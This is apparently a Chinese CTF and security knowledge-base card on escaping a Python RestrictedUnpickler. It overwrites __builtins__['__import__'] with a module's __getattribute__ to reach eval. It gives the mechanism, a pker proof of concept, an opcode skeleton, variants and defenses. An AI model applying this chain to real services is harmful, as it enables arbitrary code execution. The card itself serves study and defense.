---
id: web-python-deserialization-restricted-unpickler-import-hijack-module-getattribute
title: RestrictedUnpickler 空模块白名单下的 __import__ 劫持：把 find_class 的 __import__ 换成模块 __getattribute__，模块属性指向 __builtins__ 后 GLOBAL 取到 eval
type: scenario
domain: web
path: web/python/deserialization
technique: restricted-unpickler-import-hijack-module-getattribute-builtins
tags:
- python
- pickle
- deserialization
- sandbox-escape
- restricted-unpickler
- import-hijack
- getattribute
- builtins
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1136
  verified_at: '2026-12-13T08:57:42+08:00'
  notes: 已对照全文与11张图片核对：pyshv2的RestrictedUnpickler.find_class为module=__import__(module);return getattr(module,name)，白名单structs为空模块且name仅禁点号；卡片GLOBAL取__dict__/__builtins__/__getattribute__、SETITEM改写__builtins__[__import__]为模块__getattribute__、__dict__[structs]=__builtins__、GLOBAL(structs,get)得到dict.get再取eval的链与原文pker代码逐步一致，原理中builtins字典共享与LOAD_GLOBAL解析说明成立；图11实际为pyshv1(sys.modules自绑)的执行输出而非pyshv2，原文该题仅给pker代码无运行截图，故confidence=medium合理并已在卡中说明；与既有getattr白名单卡为不同机制（劫持find_class名字解析本身）独立价值成立，与sys.modules自绑卡仅related；标题别名正文无比赛名与source字段；未声明组件版本未填affected_versions
url: /docs/web/python/deserialization/web-python-deserialization-restricted-unpickler-import-hijack-module-getattribute/
draft: false
kb_aliases:
- find_class __import__ 劫持
- structs 空模块白名单绕过
- __getattribute__ 替换 __import__
- 模块属性别名指向 __builtins__
- GLOBAL 名字解析劫持
- RestrictedUnpickler 沙箱逃逸
---

## 一句话结论

当 `RestrictedUnpickler.find_class` 用 `module = __import__(module); return getattr(module, name)` 实现白名单、且允许一个可写的空模块（示例为 `structs`）时，可以在反序列化过程中先经 `GLOBAL` 取到该模块的 `__dict__`、`__builtins__` 与 `__getattribute__`，把 `__builtins__['__import__']` 改写成该模块的 `__getattribute__`、把模块属性 `structs.structs` 指向 `__builtins__` 字典；此后 `GLOBAL('structs','get')` 的解析路径变成 `__import__('structs')` → `structs.__getattribute__('structs')` → `__builtins__` 字典，`getattr(...,'get')` 得到 `dict.get`，再 `get('eval')` 即拿到 `builtins.eval`，白名单被完全绕过。

## 原理

- **find_class 的正常语义**：pickle 的 `GLOBAL`（`c module\nname\n`）调用 `Unpickler.find_class(module, name)`。题目实现先校验 `module` 在白名单、`name` 不含 `.`（意图限制到一级属性），然后 `module = __import__(module)`、`return getattr(module, name)`。也就是说，`name` 能取到模块的任意属性，但被限制不能跨模块、不能取二级属性。
- **可供滥用的属性**：模块的 `__dict__` 是可写字典；导入模块的 `__builtins__` 通常就是 builtins 的字典（对非 `__main__` 模块），可下标赋值；`__getattribute__` 是模块对象的属性访问方法，可以当作普通 callable 取出。
- **劫持 __import__**：`__import__` 是在 find_class 所在模块的全局命名空间中按名字查找的（builtins 字典）。把 `__builtins__['__import__']` 赋值为 `structs.__getattribute__`（一个绑定到 structs 模块的 method-wrapper），之后 find_class 再执行 `__import__('structs')` 时，实际调用的是 `structs.__getattribute__('structs')`。
- **属性别名到 __builtins__**：提前把 `structs.__dict__['structs'] = structs.__builtins__`（即给模块加一个名为 `structs` 的属性，值为 builtins 字典）。于是上述 `__getattribute__('structs')` 返回 builtins 字典，find_class 的 `module` 变成该字典，`getattr(module, name)` 变成对 dict 对象的属性查找。
- **取到 eval**：`GLOBAL('structs','get')` → `getattr(builtins_dict, 'get')` = `dict.get`（dict 的属性）；再以 `'eval'` 为参数调用它（REDUCE/OBJ），即 `__builtins__['eval']`，得到 `eval`，后续 `eval('...')` 任意代码执行。整个链只用了被允许的 `GLOBAL('structs', 无点属性名)`，绕过了“只允许 structs 模块 + 无二级属性”的限制。
- **为什么成立**：白名单校验的是“模块名与属性名文本”，而实际解析依赖运行时可变的 `__import__` 与模块 `__dict__`；攻击者在反序列化过程中先改运行时状态、再让后续 `GLOBAL` 走被污染的名字解析，等于把 find_class 变成了任意属性解析器。
- **与规范 find_class 的差异**：Python 官方实现 `__import__(module, level=0)` 后对 proto≥4 用 `_getattribute` 逐级取属性；本题实现对 module 无任何限制直接 `__import__(module)`，又允许 `__getattribute__`/`__dict__`/`__builtins__` 这类元属性通过白名单，才使劫持可行。

## 触发条件

- 反序列化端使用自定义 `RestrictedUnpickler.find_class`，实现为 `__import__(module)` + `getattr`，白名单中包含至少一个可写模块（示例为空模块 `structs`，任何真实模块也可）。
- `name` 的黑名单/限制只检查 `.` 或仅限制一级属性，允许 `__dict__`、`__builtins__`、`__getattribute__` 等元属性通过。
- 反序列化过程允许 `GLOBAL` 与 SETITEM（`s`）/SETATTR（`b`）等写状态操作；即没有禁用这些 opcode。
- 目标模块的 `__builtins__` 可写（导入模块通常为 builtins 字典），且 `__import__` 通过该字典解析。

## 利用步骤

1. 确认 find_class 源码：是否 `__import__(module)`、白名单模块列表、name 的限制；确认白名单模块可被 `GLOBAL` 引用。
2. 先取三个元属性：`GLOBAL(模块,'__dict__')`、`GLOBAL(模块,'__builtins__')`、`GLOBAL(模块,'__getattribute__')`（此时解析仍正常）。
3. 改写 `__builtins__['__import__'] = __getattribute__`（SETITEM `s`）。
4. 给模块加别名：`__dict__['模块名'] = __builtins__`（SETITEM `s`），使劫持后的 import 返回 builtins 字典。
5. 用 `GLOBAL(模块,'get')` 解析出 `dict.get`，以 `'eval'` 调用得到 eval，再调用 eval 执行任意代码（或改取 `__import__`/`system` 等）。
6. 无回显时把结果写入文件/外带；用 `pickletools.dis` 核对 opcode 顺序与栈平衡。

## PoC

```python
# pker 语法（原文 PoC 的等价表达；GLOBAL->c, 下标赋值->s, 调用->R）
__dict__ = GLOBAL('structs', '__dict__')          # 模块属性字典
__builtins__ = GLOBAL('structs', '__builtins__')  # 通常为 builtins 字典
gtat = GLOBAL('structs', '__getattribute__')      # 模块的 __getattribute__ 方法
__builtins__['__import__'] = gtat                 # 劫持 find_class 使用的 __import__
__dict__['structs'] = __builtins__                # structs.structs = builtins 字典
builtin_get = GLOBAL('structs', 'get')            # find_class -> __import__('structs') -> __getattribute__('structs') -> getattr(dict,'get') = dict.get
eval = builtin_get('eval')                        # __builtins__['eval']
eval('print(123)')                                # 任意代码执行
return
```

对应的 opcode 骨架（协议 0，实际可用 pker 生成）：

```text
cstructs
__dict__
p0
0cstructs
__builtins__
p1
0cstructs
__getattribute__
p2
0g1
S'__import__'
g2
sp3
0g0
S'structs'
g1
sp4
0cstructs
get
(g3  ...
```

（`s` 为 SETITEM：value/key/容器；`p/g` 复用 memo；完整字节可用 pker 生成后 `pickletools.dis` 核对。）

## 变体与关联

- **白名单换成真实模块**：任何被允许且可写的模块（如 `os`、业务模块）都能用同样的“元属性 + 劫持 __import__ + 属性别名”套路；空模块只是把可利用面的限制降到最低。
- **不劫持 __import__ 的其它路径**：白名单允许 `builtins.getattr` 时直接取 eval（库内 `restricted-unpickler-getattr-bypass`）；只允许 `sys` 时用 SETITEM 重绑 `sys.modules`（库内 `pickle-sys-modules-self-rebind`）；允许 `os`/`subprocess` 等直接调用。本卡的差异是**劫持 find_class 的模块解析函数本身**，不再依赖白名单里存在可执行对象。
- **如果 __builtins__ 是模块对象而非 dict**：改用 `GLOBAL(模块,'__builtins__')` 取到模块后写其 `__dict__`，或直接 `__dict__['模块名'] = builtins 模块` 并相应调整 `get` 的获取方式。
- **与 GLOBAL 引用/BUILD 篡改卡的区别**：`pickle-global-module-state-tamper-bypass` 是改模块变量通过业务比较；本卡是改 find_class 的名字解析路径本身，属于沙箱逃逸。

## 检测与防御

- **find_class 实现**：不要对用户可控的 `module` 字符串调用 `__import__`；改为静态映射表 `{(module,name): object}`，只返回显式允许的对象；禁止 `__dict__`、`__builtins__`、`__getattribute__`、`__subclasses__` 等以 `__` 开头的元属性。
- **opcode 层**：禁用 `GLOBAL` 到非业务类、禁用 SETITEM/SETATTR 对模块/字典状态的写入，或用 `pickle.loads(..., fix_imports=...)` 之外的白名单反序列化器（如 `safe-pickle` 类实现）。
- **进程隔离**：反序列化在受限子进程/容器中进行，限制文件、网络与权限；不可信输入禁止使用 pickle。
- **检测特征**：pickle 流中出现对 `__dict__`/`__builtins__`/`__getattribute__` 的 GLOBAL、`__import__` 键的 SETITEM、给模块设置与自己同名的属性；find_class 侧可记录每次 (module,name) 解析并告警元属性访问。
